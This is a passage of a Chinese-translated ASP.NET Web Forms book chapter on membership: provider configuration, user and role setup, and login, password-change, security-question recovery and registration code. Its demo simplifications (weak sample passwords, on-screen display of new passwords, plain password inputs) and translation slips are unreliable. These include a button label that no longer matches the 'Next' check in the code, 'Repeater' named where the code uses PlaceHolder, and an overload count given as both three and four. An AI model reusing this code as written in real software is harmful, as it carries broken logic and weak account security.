| `userIsOnlineTimeWindow` | 指定在收到请求后，用户仍被视为正在使用应用程序的分钟数。默认值为 `15`。我们将在本章后面的“综合应用”部分使用此功能。 |

通过表 26-2，你可以看到默认的成员资格配置将通用存储提供程序指定为成员资格数据的来源，并接受默认的哈希算法和在线时间值。大多数成员资格配置都应用于存储提供程序。在表 26-3 中，你可以看到可应用于通用提供程序及其内置等效项的属性。如果省略某个属性，成员资格功能会定义默认值，并且通用提供程序在更新 `Web.config` 文件时会更改其中一些值。我们在表 26-3 中显示了这两个值。

**表 26-3.** `membership/providers/add` 配置元素定义的属性

| 名称 | 描述 |
| --- | --- |
| `applicationName` | 单个成员资格数据库可以存储来自多个应用程序的数据，但你可以通过重复使用相同的 `applicationName` 值在应用程序之间共享成员资格数据。默认值为 `/`。 |
| `commandTimeout` | 设置成员资格提供程序等待 SQL 数据库响应查询的秒数。默认值为 `30`。 |
| `connectionStringName` | 设置用于与数据库通信的连接字符串的名称。 |
| `enablePasswordRetrieval` | 指定提供程序是否支持密码检索，即允许通过 `MembershipUser.GetPassword` 方法从数据库中读取密码值。 |



如果密码已进行哈希处理或加密（请参阅 `passwordFormat` 属性），则此值应设置为 `false`（默认值）。

| | `enablePasswordReset` | 指定是否可以使用 `Membership.ResetPassword` 方法重置密码。默认值为 `true`。 |
| | `maxInvalidPasswordAttempts` | 指定在帐户被锁定之前允许的身份验证失败尝试次数。默认值为 `5`，但通用提供程序会将其更改为 `10`。 |
| | `minRequiredNonalphanumericCharacters` | 指定新密码所需的最少非字母数字字符数。默认值为 `1`，但通用提供程序会将其更改为 `0`。 |
| | `minRequiredPasswordLength` | 指定新密码的最小长度。默认值为 `7`，但通用提供程序会将其更改为 `6`。 |
| | `passwordAttemptWindow` | 指定跟踪失败身份验证尝试的分钟数。每次额外的失败都会重置此时间窗口，直到提供正确的凭据或帐户被锁定。默认值为 `10`。 |
| | `passwordFormat` | 指定使用 `System.Web.Security.MembershipPasswordFormat` 枚举中的值将密码存储在数据库中的方式。这些值为 `Clear`（密码以纯文本形式存储）、`Hashed`（存储哈希代码）和 `Encrypted`。默认值为 `Hashed`。请勿使用 `Clear` 值——这很危险。 |
| | `passwordStrengthRegularExpression` | 指定用于验证新密码的正则表达式。默认值为空字符串 (`""`)，允许所有密码。 |
| | `requiresQuestionAndAnswer` | 指定密码重置和恢复是否需要质询问题和答案。默认值为 `true`，但通用提供程序会将其更改为 `false`。 |
| | `requiresUniqueEmail` | 指定每个帐户是否需要使用唯一的电子邮件地址创建。默认值为 `true`，但通用提供程序会将其更改为 `false`。 |

### 调整配置

在大多数情况下，我们对安装通用提供程序时创建的配置感到满意，但需要进行一些更改。

首先，我们希望微调成员资格存储提供程序的配置，并更改某些属性的值，如清单 26-4 所示。

**清单 26-4.** 更改成员资格存储提供程序的配置

```
<membership defaultProvider="DefaultMembershipProvider">
  <providers>
    <add name="DefaultMembershipProvider"
          type="System.Web.Providers.DefaultMembershipProvider"
          connectionStringName="DefaultConnection"
          enablePasswordRetrieval="false"
          enablePasswordReset="true"
          requiresQuestionAndAnswer="true"
          requiresUniqueEmail="true"
          maxInvalidPasswordAttempts="5"
          minRequiredPasswordLength="6"
          minRequiredNonalphanumericCharacters="0"
          passwordAttemptWindow="10"
          applicationName="/" />
  </providers>
</membership>
```

其次，安装通用提供程序会创建用于角色的 `Web.config` 元素，但会将其保持禁用状态。我们将在本章中使用角色，因此需要将 `roleManager` 元素上的 `enabled` 属性设置为 `true`，如清单 26-5 所示。

**清单 26-5.** 在 Web.config 文件中启用角色

```
...
<roleManager defaultProvider="DefaultRoleProvider"enabled="true">
  <providers>
    <add name="DefaultRoleProvider" type="System.Web.Providers.DefaultRoleProvider"
      connectionStringName="DefaultConnection"
      applicationName="/" />
  </providers>
</roleManager>
...
```

### 创建用户和角色

设置成员资格的下一步是添加一些初始用户并将他们分配到角色。为此，我们将使用网站管理工具（称为 WSAT），它提供了配置和填充成员资格数据库的基本支持。

要启动 WSAT，请从 Visual Studio 的 `Project` 菜单中选择 `ASP.NET Configuration`。Visual Studio 将打开一个浏览器窗口并加载 WSAT，您可以在图 26-1 中看到它。

![9781430242543_Fig26-01.jpg](img/9781430242543_Fig26-01.jpg)

图 26-1. 网站管理工具

WSAT 非常基础，但能完成工作，值得探索。我们发现，在填充成员资格数据库时，从角色开始更容易。单击 WSAT 窗口顶部的 `Security` 选项卡，然后单击屏幕底部的 `Create or Manage Roles` 链接。

![image](img/sq.jpg) **提示** 有一个 WSAT 向导可以帮助您设置端到端的成员资格配置，但我们发现它并不总是可靠的。我们建议您像上一章那样手动配置应用程序。

在 `New Role Name` 字段中输入 `users`，然后单击 `Add Role` 按钮。您将看到出现一个新部分，显示成员资格数据库现在包含一个角色。重复此过程以创建第二个名为 `admins` 的组。创建完两个角色后，再次单击 `Security` 选项卡。然后点击 `Manage Users` 链接。

单击 `Create new user` 链接，并使用表 26-4 中为用户 Joe 显示的详细信息填写表单，确保在单击 `Create User` 按钮之前选中 `users` 角色。使用表中的数据为 Jacqui 重复该过程。

表 26-4. 通过 WSAT 创建用户的数据值

| 字段 | Joe 的数据 | Jacqui 的数据 |
| --- | --- | --- |
| 用户名 | `Joe` | `Jacqui` |
| 密码/确认密码 | `secret` | `supersecret` |
| 电子邮件 | `joe@apress.com` | `jacqui@apress.com` |
| 安全问题 | `What month were you born?` | `What is your favorite color?` |
| 安全答案 | `January` | `Green` |
| 角色 | `users` | `users, admin` |

### 使用成员资格执行身份验证

我们不需要对我们的授权策略进行任何更改，因为我们在成员资格数据库中定义了与第 25 章中静态创建的角色相同的角色。但我们确实需要更改执行身份验证的方式，以便使用数据库中的数据。在清单 26-6 中，您可以看到我们对 `/Account/Login.aspx.cs` 代码隐藏文件所做的更改。

**清单 26-6.** 更新 `/Account/Login.aspx.cs` 代码隐藏文件以使用成员资格

```
using System;
using System.Web.Security;

namespace ManagingUsers.Account {
    public partial class Login : System.Web.UI.Page {
        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                string user = Request["user"];
                string pass = Request["pass"];
                string action = Request["action"];
                if (action == "login" && Membership.ValidateUser(user, pass)) {
                    FormsAuthentication.RedirectFromLoginPage(user, false);
                } else {
                    message.Style["visibility"] = "visible";
                }
            } else if (Request.IsAuthenticated) {
                Response.StatusCode = 403;
                Response.SuppressContent = true;
                Context.ApplicationInstance.CompleteRequest();
            }
        }
    }
}
```

我们只需要做一处更改：将第 25 章中静态定义的凭据替换为对 `Membership.ValidateUser` 方法的调用。



该方法接收提供的用户名和密码，如果与数据库中存储的值匹配，则返回 `true`。我们仍需自行设置身份验证 Cookie，因为成员资格仅处理数据，但通过这一小改动，我们的应用程序已进阶到可从数据库验证用户身份的阶段。

### 使用成员资格

成员资格功能的入口是 `System.Web.Security.Membership` 类，该类定义了许多支持用户管理的静态方法。例如，我们在上一节中用于执行身份验证的 `ValidateUser` 方法，但还有其他可用方法，如表 26-5 所述。

表 26-5. 成员资格类定义的方法

| 名称 | 描述 |
| --- | --- |
| `CreateUser(user, pass)CreateUser(user, pass, email)` | 在数据库中创建新用户记录。此方法返回一个 `MembershipUser` 对象，我们将在下文介绍。（此方法还有其他版本，允许你在 `MembershipUser` 对象中填充更多字段。） |
| `DeleteUser(user)DeleteUser(user, deleteData)` | 从数据库中删除指定用户。`deleteData` 参数是一个 `bool` 类型，当设置为 `true` 时，会促使成员资格从角色和配置文件数据库中删除与该用户相关的所有数据。 |
| `FindUsersByEmail(term)FindUsersByName(term)` | 返回一个 `MembershipUser` 对象集合，其中用户的电子邮件地址或用户名包含指定的搜索词。 |
| `GeneratePassword(length, chars)` | 创建一个指定长度和指定非字母数字字符数量的随机密码。 |
| `GetAllUsers()` | 返回一个 `MembershipUser` 对象集合，代表数据库中的所有用户。 |
| `GetNumberOfUsersOnline()` | 返回在 `userIsOnlineTimeWindow` 属性指定的时间窗口内发出请求的用户数量。我们将在“综合应用”部分演示此方法。 |
| `GetUser()GetUser(update)` | 返回一个 `MembershipUser` 对象，代表当前请求已验证的用户。默认情况下，最后活动计时器会更新，但可以通过将 `update` 参数设置为 `false` 来避免。 |
| `GetUser(key)GetUser(name)GetUser(key, update)GetUser(name, update)` | 返回一个 `MembershipUser` 对象，代表与指定唯一键或用户名关联的用户。默认情况下，最后活动计时器会更新，但可以通过将 `update` 参数设置为 `false` 来避免。 |
| `GetUserNameByEmail(email)` | 获取与指定电子邮件地址关联的用户名。 |
| `UpdateUser(user)` | 使用 `MembershipUser` 对象中的数据更新数据库。 |
| `ValidateUser(user, password)` | 根据数据库验证凭据。 |

除了表中显示的方法外，`Membership` 类还定义了一组属性，这些属性对应于 `membership` 元素上的属性和存储提供程序的注册，如表 26-3 所述。`Membership` 类中的许多方法都使用 `MembershipUser` 类来表示用户记录。我们将在后续部分展示所有这些部分如何协同工作，但为了奠定基础，我们在表 26-6 中列出了 `MembershipUser` 定义的属性和方法。

表 26-6. MembershipUser 类定义的属性和方法

| 名称 | 描述 |
| --- | --- |
| `Comment` | 获取或设置注释。 |
| `Email` | 获取或设置用户的电子邮件地址。 |
| `IsApproved` | 获取或设置用户是否可以被验证。当设置为 `false` 时，即使提供了正确的凭据，`Membership.ValidateUser` 方法也会返回 `false`。 |
| `IsLockedOut` | 如果用户被阻止通过 `Membership.ValidateUser` 方法进行验证，则返回 `true`。锁定通常在用户多次提供错误凭据时触发。 |
| `IsOnline` | 如果用户当前正在使用应用程序，则返回 `true`。 |
| `CreationDateLastActivityDateLastLockoutDateLastLoginDateLastPasswordChangedDate` | 这些属性返回 `DateTime` 对象，指定用户记录状态更改的时间。 |
| `PasswordQuestion` | 获取密码恢复问题。（请参阅“执行密码恢复”部分。） |
| `UserName` | 获取用户名。 |
| `ChangePassword(old, new)` | 更改用户密码。参数是旧密码和新密码。如果密码已更新，此方法返回 `true`，否则返回 `false`。 |
| `ChangePasswordQuestionAndAnswer(password, question, answer)` | 更改密码恢复问题和答案。参数是当前密码以及新的问题和答案。如果数据已更新，此方法返回 `true`，否则返回 `false`。 |
| `GetPassword()GetPassword(answer)` | 返回当前用户的密码。此方法依赖于 `enablePasswordRetrieval` 配置属性设置为 `true`。参数是用户对密码问题的回答，如果 `requiresQuestionAndAnswer` 配置属性设置为 `true`，则必须指定。 |
| `ResetPassword()ResetPassword(answer)` | 将用户密码更改为由 `Membership.GeneneratePassword` 方法生成的值。此方法要求 `enablePasswordReset` 配置属性为 `true`。参数是用户对密码问题的回答，如果 `requiresQuestionAndAnswer` 配置属性设置为 `true`，则必须指定。 |
| `UnlockUser()` | 解锁用户帐户。通常调用此方法是为了让用户在多次尝试失败后能够被验证。 |

在接下来的部分中，我们将构建成员资格功能提供的功能，以执行一系列用户管理和自我管理任务。

![image](img/sq.jpg) **提示** ASP.NET 包含一些执行其中部分任务的控件。我们将在本书的第 3 部分中展示它们的工作原理。你现在应该已经明白，我们认为理解底层功能的工作原理很重要，因此本章我们将重点放在详细技术上。

### 执行密码更改

管理用户时我们需要提供的最基本功能之一就是更改密码的能力。这是一个易于实现的功能，你可以在清单 26-7 中看到我们是如何实现的，该清单显示了 `Account` 文件夹中名为 `Change.aspx` 的 Web 表单的内容。

**清单 26-7**。`/Account/Change.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Change.aspx.cs" Inherits="ManagingUsers.Account.Change" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head id="Head1" runat="server">
    <title></title>
    <style>
        div { margin-bottom: 20px; }
        label { display: inline-block; margin-right: 5px; width: 150px;}
        span.
```



```css
error { color: red; margin-bottom:10px; display: block;}
```

```html
</style> </head> <body>
    <form id="form1" runat="server">
        <h3>更改密码</h3>
        <asp:PlaceHolder ID="error" Visible="false" runat="server">
            <span id="message" class="error" runat="server"></span>
        </asp:PlaceHolder>
        <asp:PlaceHolder ID="usernamePh" runat="server" Visible="true">
            <div><label>用户名：</label>
                <input id="user" name="user" runat="server"/>
            </div>
        </asp:PlaceHolder>
        <asp:PlaceHolder ID="oldpasswordPh" runat="server" Visible="true">
            <div><label>旧密码：</label>
                <input id="oldpass" name="oldpass" type="password" runat="server"/>
            </div>
        </asp:PlaceHolder>
        <div><label>新密码：</label>
            <input id="newpass1" name="newpass1" type="password" runat="server"/></div>
        <div><label>新密码（再次输入）：</label>
            <input id="newpass2" name="newpass2" type="password" runat="server"/></div>
        <div>
            <input type="submit" value="更改密码"/>
        </div>
    </form>
</body> </html>
```

此 Web 表单包含用于收集用户信息的输入元素——用户名、当前密码和新密码（输入两次）。我们使用了 `PlaceHolder` 控件来控制哪些 `input` 元素显示给用户。我们在第 3 部分中详细介绍了 `PlaceHolder` 控件，但简而言之，该控件包含的元素仅在 `Visible` 属性设置为 `true` 时才会添加到响应中。我们使用 `PlaceHolder` 控件来显示或隐藏简单的错误消息。我们还使用它是因为我们将在本章后面部分将此 Web 表单作为其他用户管理流程的一部分进行重用（包括下一节中的密码恢复）。

你可以在清单 26-8 中看到该 Web 表单的代码隐藏类，其中显示了 `/Account/Change.aspx.cs` 文件的内容。

***清单 26-8***。`/Account/Change.apsx.cs` 代码隐藏文件的内容

```csharp
using System;
using System.Web.Security;

namespace ManagingUsers.Account {
    public partial class Change : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {

            usernamePh.Visible = !Request.IsAuthenticated;
            oldpasswordPh.Visible = Session["oldpass"] == null;

            if (IsPostBack) {
                MembershipUser user = Request.IsAuthenticated
                    ? Membership.GetUser() : Membership.GetUser(Request["user"]);

                string newpass = Request["newpass1"];

                if (user == null || newpass != Request["newpass2"]
                        || Server.HtmlEncode(newpass) != newpass) {
                    ReportError();
                } else {
                    try {
                        user.ChangePassword((Session["oldpass"]
                            ?? Request["oldpass"]).ToString(), newpass);
                        Session.Remove("oldpass");
                        FormsAuthentication.SignOut();
                        Response.Redirect(FormsAuthentication.LoginUrl);
                    } catch (Exception) {
                        ReportError();
                    }
                }
            }
        }

        protected void ReportError() {
            message.InnerText = "错误：未知用户名或密码不正确/无效";
            error.Visible = true;
        }
    }
}
```

清单中的大部分代码从表单中获取值并检查其有效性。有两个语句特定于成员资格系统。第一个获取一个 `MembershipUser` 对象：

```csharp
... MembershipUser user = Request.IsAuthenticated
    ? Membership.GetUser() : Membership.GetUser(Request["user"]); ...
```

如果请求已通过身份验证，我们就已经知道用户名（在这种情况下，我们会隐藏用户名 `input`）。对于未经身份验证的请求，我们使用表单中的值。如果不存在名为 `oldpass` 的会话数据值，我们会从用户那里收集旧密码——我们这样做是为了后续使用。现在可以忽略它。一旦我们获得了旧密码和新密码的值（并执行了一些基本检查以确保新密码匹配且不包含危险字符），我们就更改密码：

```csharp
... user.ChangePassword((Session["oldpass"] ?? Request["oldpass"]).ToString(), newpass); ...
```

密码更改后，我们使用 `FormsAuthentication.SignOut` 方法（在第 25 章中描述）将用户从应用程序中注销，并将用户重定向到身份验证页面，以便可以使用新密码。最后一步是向我们在第 25 章中创建的母版页添加一个链接，以便经过身份验证的用户可以轻松更改其密码。（未经身份验证的用户可以直接请求 `/Account/Change.aspx` Web 表单。）你可以在清单 26-9 中看到我们对 `Auth.Master` 文件所做的更改。

***清单 26-9***。在 `Auth.Master` 文件中添加指向更改密码 Web 表单的链接

```html
... <div class="auth">
    <span id="authGreeting" runat="server"><%: GetGreeting() %></span>
    <span><a href="Account/Change.aspx">更改密码</a></span>
    <button id="authAction" name="authAction" value="auth"
        type="submit" runat="server">登录</button>
</div> ...
```

你可以通过请求 `/Account/Change.aspx` Web 表单，或者请求 `/` URL、以用户 Joe 身份进行身份验证并单击浏览器窗口顶部的链接来测试密码更改功能，如图 26-2 所示。

![9781430242543_Fig26-02.jpg](img/9781430242543_Fig26-02.jpg)

图 26-2。从经过身份验证的请求使用更改密码 Web 表单

### 执行密码恢复

用户发现密码很难记住，尤其是当我们要求他们遵守关于最小长度和可接受字符类型的规则时。不可避免地，用户会忘记他们的密码，因此我们需要提供一种方法来让他们重置账户，这被称为*密码恢复*。密码恢复的形式是用户回答一个*密码恢复问题*，如果答案正确，则能够提供新密码或被分配一个新的随机密码。为了执行密码恢复，我们在 `Account` 文件夹中添加了一个名为 `Recover.aspx` 的新 Web 表单。你可以在清单 26-10 中看到此文件的内容。

***清单 26-10***。`/Account/Recover.aspx` 文件的内容

```html
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Recover.aspx.cs" Inherits="ManagingUsers.Account.Recover" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        div.details { margin-bottom: 20px; }
        label { display: inline-block; margin-right: 5px;}
        span.
```



```html
<style>
    .error { color: red; margin-bottom:10px; display: block;}
</style>
</head>
<body>
    <form id="form1" runat="server">
        <h3>密码恢复</h3>
        <asp:PlaceHolder ID="error" Visible="false" runat="server">
            <span id="message" class="error" runat="server"></span>
        </asp:PlaceHolder>
        <asp:PlaceHolder ID="username" runat="server" Visible="true">
            <div class="details">
                <label>输入用户名：</label>
                <input id="user" name="user" runat="server"/>
            </div>
        </asp:PlaceHolder>
        <asp:PlaceHolder ID="question" Visible="false" runat="server">
            <div class="details">
                <label id="questionLabel" runat="server"></label>
                <input name="answer"/>
            </div>
        </asp:PlaceHolder>
        <asp:PlaceHolder ID="newpass" Visible="false" runat="server">
            <div class="details">您的新密码是：<b>
                <span id="password" runat="server"></span></b></div>
        </asp:PlaceHolder>
        <div>
            <input type="submit" id="task" name="task" value="下一步" runat="server"/>
        </div>
    </form>
</body>
</html>

我们使用了更多的`Repeater`控件，以便在从用户获取信息时，有选择性地将元素包含在发送给浏览器的响应中。你可以在清单 26-11 中看到驱动该过程的代码，其中展示了`/Account/Recover.aspx.cs`代码隐藏文件的内容。

**清单 26-11.** `/Account/Recover.aspx.cs`文件的内容

```csharp
using System;
using System.Web.Security;

namespace ManagingUsers.Account {
    public partial class Recover : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                if (task.Value == "Next") {
                    MembershipUser mUser = Membership.GetUser(Request["user"]);
                    if (mUser != null) {
                        question.Visible = true;
                        questionLabel.InnerText = mUser.PasswordQuestion;
                        if (Request["answer"] != null) {
                            try {
                                string newPassword =
                                    mUser.ResetPassword(Request["answer"]);
                                username.Visible = false;
                                question.Visible = false;
                                newpass.Visible = true;
                                password.InnerText = newPassword;
                                task.Value = "Log In";
                            } catch (MembershipPasswordException) {
                                ReportError("Wrong answer");
                            }
                        }
                    } else {
                        ReportError("Unknown username");
                    }
                } else if (task.Value == "Restart") {
                    Response.Redirect(Request.Path);
                } else {
                    Response.Redirect(FormsAuthentication.LoginUrl);
                }
            }
        }

        protected void ReportError(string errorMsg) {
            message.InnerText = "Error: " + errorMsg;
            error.Visible = true;
            task.Value = "Restart";
        }
    }
}
```

我们需要支持多阶段的恢复过程，因为我们不知道用户的密码恢复问题是什么。这意味着我们必须先获取用户名，然后才能显示问题。我们本可以为所有用户创建相同的密码恢复问题，但我们更倾向于让用户自己选择。这样做的缺点是，我们必须先获取用户名，然后才能从数据库中获取恢复问题。

我们通过调用`Membership.GetUser`方法来获取代表用户的`MembershipUser`对象，并读取`PasswordQuestion`属性的值来实现这一点。然后调用`MembershipUser.ResetPassword`方法，该方法接收用户为恢复问题提供的答案。如果用户提供了正确答案，则会生成一个新密码；如果答案错误，则会抛出`MembershipPasswordException`异常。

密码恢复过程非常简单，因为我们所需的一切都由`Membership`和`MembershipUser`类定义。你可以通过启动应用程序并请求`/Account/Recover.aspx` URL 来查看恢复过程是如何工作的。

![image](img/sq.jpg)

**提示** 如果你无法访问`/Account/Recover.aspx` Web 表单，可能是因为你没有在章节开始时更新`Web.config`文件。我们做的一项更改是添加了一个授权策略，允许未经身份验证的用户访问`/Account`文件夹。我们遵循惯例，将`/Account`文件夹用于身份验证和密码恢复等功能，因为这允许我们创建一个简单的授权策略，而不会影响应用程序的其余部分。

输入用户名`Joe`，然后点击`下一步`按钮。你将看到`Joe`的恢复问题，该问题询问他的出生月份。输入`January`，然后点击`下一步`按钮生成一个新密码。`MembershipUser.ResetPassword`方法会自动更新成员资格数据库，因此你可以点击`登录`按钮重定向到登录页面。你可以在图 26-3 中看到恢复过程的外观。（为了保持示例简单，我们向用户显示了新密码。在实际项目中，我们会通过电子邮件发送新密码。）

![9781430242543_Fig26-03.jpg](img/9781430242543_Fig26-03.jpg)

图 26-3. 密码恢复过程

### 将密码恢复集成到密码更改中

我们的密码恢复策略的问题在于，它会生成如下所示的密码：

```
K(xh4&W}oP(YHJ
```

即使是最勤奋、最有动力的用户，也很难处理这样的密码。我们最终得到这样的密码，是因为默认的 ASP.NET 密码策略设置为生成包含大量非字母数字字符的密码。我们可以通过配置提供程序来设置最小限制，但无法设置上限。为了解决这个问题，我们将基于上一节创建的更改密码 Web 表单进行构建，让用户选择自己的新密码。在清单 26-12 中，你可以看到我们在`Recover.aspx.cs`文件中所做的更改。

**清单 26-12.** 在`Recover.aspx.cs`文件中调用更改密码 Web 表单

```csharp
...
protected void Page_Load(object sender, EventArgs e) {
    if (IsPostBack) {
        if (task.Value == "Next") {
            MembershipUser mUser = Membership.GetUser(Request["user"]);
            if (mUser != null) {
                question.Visible = true;
                questionLabel.InnerText = mUser.PasswordQuestion;
                if (Request["answer"] != null) {
                    try {
                        string newPassword = mUser.ResetPassword(Request["answer"]);
                        Session["oldpass"] = newPassword;
                        FormsAuthentication.SetAuthCookie(mUser.UserName, false);
                        Response.Redirect("/Account/Change.aspx");
                        //username.Visible = false;
                        //question.Visible = false;
                        //newpass.Visible = true;
                        //password.InnerText = newPassword;
                        //task.
```



```csharp
Value = "Log In";                     } catch (MembershipPasswordException) {                         ReportError("Wrong answer");                     }                 }             } else {                 ReportError("Unknown username");             }         } else if (task.Value == "Restart") {             Response.Redirect(Request.Path);         } else {             Response.Redirect(FormsAuthentication.LoginUrl);         }     } } ...
```

我们从 `ResetPassword` 方法获取新密码，并将其存储为会话状态值。我们对当前请求进行身份验证（即使用户不知道新密码，他们也已经通过恢复过程确认了身份），然后将浏览器重定向到 `/Account/Change.aspx` Web 窗体。

`Change.aspx` Web 窗体查找我们存储的会话数据项，并将其用作密码更改过程中的旧密码。这允许用户选择自己的密码，而无需看到由 `Membership` 类生成的不可用密码。

### 设置密码策略

没有人喜欢密码。开发人员和管理员不喜欢密码，因为它们会带来安全风险，并且需要密码恢复等功能。用户不喜欢密码，因为 Web 应用程序要求密码越来越长、越来越复杂。

关于密码，最重要的一点是理解它们并不能提供太多安全性。用户会想方设法设置尽可能简单的密码。如果你接受任何密码，那么你应该会看到大量账户使用 `password` 来保护。如果你要求包含数字，那么会看到 `password123`；如果你要求包含数字和非字母数字字符，那么会看到 `password123!`。请记住，用户会分享他们的密码，用密码交换糖果，并将他们所有 Web 应用程序的密码设置为同一个短语。

即使你让用户创建了安全的密码，你的应用程序也不一定总是安全的。你可能在应用程序中创建了一个安全漏洞，你的同事可能将你的账户数据出售给黑客，或者你可能将备份文件遗落在火车上。而且，如果你的密码数据库泄露，无论你将密码设置得多么复杂，近年来密码破解技术的进步都会在几小时或几天内找到你所有用户的密码。（正因如此，你绝不应为 `passwordFormat` 属性指定 `Clear` 选项。对密码进行哈希处理并不能提供无限期的保护，但总比以纯文本形式存储要好。）

鉴于密码的局限性，除非你有真正有价值的东西需要保护（如银行信息、医疗数据等），否则你应该允许用户选择他们觉得方便且容易记住的密码。简而言之，如果你的应用程序托管的是猫咪图片或餐厅评论，你应该放松一些要求。你甚至可以将身份验证委托给第三方，如 Google 或 Facebook（该过程在 `http://blogs.msdn.com/b/webdev/archive/2012/08/15/oauth-openid-support-for-webforms-mvc-and-webpages.aspx` 中有描述）。如果你*确实*在保护有价值的东西，你的用户会更愿意参与安全流程。你应该考虑多因素安全，如第 25 章所述。

### 执行注册

使用 WSAT 创建用户最初可以很好地填充成员资格数据库，但许多应用程序希望允许用户创建自己的账户。为了支持这一点，我们在 `Account` 文件夹中添加了一个名为 `Register.aspx` 的 Web 窗体。你可以在清单 26-13 中查看此文件夹的内容。

**清单 26-13.** `/Account/Register.aspx` 文件的内容

```aspx
<%@ Page Language="C#" AutoEventWireup="true" 
    CodeBehind="Register.aspx.cs" Inherits="ManagingUsers.Account.Register" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        div { margin-bottom: 20px; }
        label { display: inline-block; margin-right: 5px; width: 150px;}
        span.error { color: red; margin-bottom:10px; display: block;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <h3>创建账户</h3>
        <asp:PlaceHolder ID="error" Visible="false" runat="server">
            <span id="message" class="error" runat="server"></span>
        </asp:PlaceHolder>
        <div><label>用户名：</label><input name="user"/></div>
        <div><label>电子邮件：</label><input name="email" /></div>
        <div><label>密码：</label><input name="pass" /></div>
        <div>
            <label>恢复问题：</label>
            <select name="question">
                <option>你出生在哪个月？</option>
                <option>你最喜欢的颜色是什么？</option>
                <option>你的第一只宠物叫什么名字？</option>
            </select>
        </div>
        <div><label>答案：</label><input name="answer" /></div>
        <div>
            <button type="submit">创建账户</button>
        </div>

    </form>
</body>
</html>
```

此 Web 窗体包含 `input` 元素，用于收集新账户的详细信息——用户名、密码、电子邮件地址以及密码恢复问题和答案。（为简单起见，我们对密码使用了标准的 `input` 元素，但更常见的做法是使用 `password` 变体并收集两个值进行比较。）我们使用 `select` 元素来限制密码恢复问题的选择。你可以在清单 26-14 中看到我们如何处理表单数据，该清单显示了 `/Account/Register.aspx.cs` 文件的内容。

![image](img/sq.jpg) **提示** 我们只收集创建新成员资格账户所需的基本信息。你的注册过程可以收集其他信息（地址、偏好、付款详情等），并将其存储为配置文件数据，如第 18 章所述。

**清单 26-14.** `/Account/Register.aspx.cs` 代码隐藏文件的内容

```csharp
using System;
using System.Web.Security;

namespace ManagingUsers.Account
{
    public partial class Register : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {

            if (IsPostBack) {
                string username = Request["user"];
                string password = Request["pass"];
                string email = Request["email"];
                string question = Request["question"];
                string answer = Request["answer"];

                if (username == "" || password == ""|| email == "" || answer == "") {
                    ReportError("所有字段都必须填写");
                } else {
                    MembershipCreateStatus status;
                    MembershipUser user =  Membership.CreateUser(username, password,
                        email, question, answer, true, out status);

                    if (status == MembershipCreateStatus.Success) {
                        Roles.AddUserToRole(username, "users");
                        FormsAuthentication.SetAuthCookie(username, false);
                        Response.Redirect("/");
                    } else {
                        ReportError(status.ToString());
                    }
                }
            }
        }

        protected void ReportError(string errorMsg) {
            message.InnerText = "错误：" + errorMsg;
            error.Visible = true;
        }
    }
}
```

我们从 `HttpRequest` 对象获取表单值。我们需要一组完整的值来创建账户，因此如果任何值等于空字符串，我们会显示错误。

![image](img/sq.jpg) **提示** 这是一种验证用户提供值的粗略方法。



我们在第 3 部分中向您展示了更优的技术。

### 创建用户账户

如果已获取所有必需的值，我们就调用 `Membership.CreateUser` 方法。`CreateUser` 方法共有三个版本。具体使用哪个版本，取决于 `Web.config` 文件中 provider 元素的配置。这四个版本在表 26-7 中进行了说明。

**表 26-7.** `Membership.Create` 方法的重载版本

| 方法 | 描述 |
| --- | --- |
| `CreateUser(user, pass)` | 使用指定的用户名和密码创建账户。 |
| `CreateUser(user, pass, email)` | 使用指定的用户名、密码和电子邮件地址创建账户。当 `requiresUniqueEmail` 属性为 `true` 时使用此方法。 |
| `CreateUser(user, pass, email, question, answer, approved, status)` | 使用指定的用户名、密码、电子邮件、密码恢复问题和答案创建账户。`approved` 参数指定用户是否可以登录。`status` 参数是一个 `out` 参数，用于报告创建操作的状态。（详见下文。）当 `requiresQuestionAndAnswer` 属性为 `true` 时使用此方法。 |

由于我们在 `Web.config` 文件中将 `requiresQuestionAndAnswer` 属性设置为 `true`，因此必须使用接受密码恢复问题和答案的 `CreateUser` 方法版本：

```
...
MembershipCreateStatus status;
MembershipUser user = Membership.CreateUser(username, password, email, question,
    answer, true, out status);
...
```

如果操作成功，`CreateUser` 方法会返回一个 `MembershipUser` 对象；如果出现问题，则返回 `null`。操作结果的详细信息由 `out` 参数 `status` 提供，`CreateUser` 会将其设置为 `MembershipCreateStatus` 枚举中的一个值，该枚举定义了表 26-8 中所示的值。

**表 26-8.** `MembershipCreateStatus` 枚举定义的值

| 值 | 描述 |
| --- | --- |
| `DuplicateUserName`<br>`DuplicateEmail` | 用户名或电子邮件已存在于数据库中。仅当配置属性 `requiresUniqueEmail` 为 `true` 时，才会遇到电子邮件重复的情况。 |
| `InvalidUserName`<br>`InvalidPassword`<br>`InvalidQuestion`<br>`InvalidAnswer`<br>`InvalidEmail` | 某个参数无效。 |
| `ProviderError` | 由于存储提供程序遇到错误，账户未创建。 |
| `Success` | 用户已成功创建，未出现问题。 |
| `UserRejected` | 由于提供程序定义的原因，账户未创建。这是提供程序强制执行任何策略时的通用值。 |

### 将用户分配到角色

创建用户账户并非注册过程的终点。我们需要将用户分配到角色，因为我们的授权策略要求用户属于 `users` 角色才能访问应用程序中的大部分内容。如果对 `CreateUser` 方法的调用返回 `MembershipCreateStatus.Success` 值，我们就将新账户分配到 `users` 角色，如下所示：

```
...
if (status == MembershipCreateStatus.Success) {
    Roles.AddUserToRole(username, "users");
    FormsAuthentication.SetAuthCookie(username, false);
    Response.Redirect(FormsAuthentication.LoginUrl);
} else {
    ReportError(status.ToString());
}
...
```

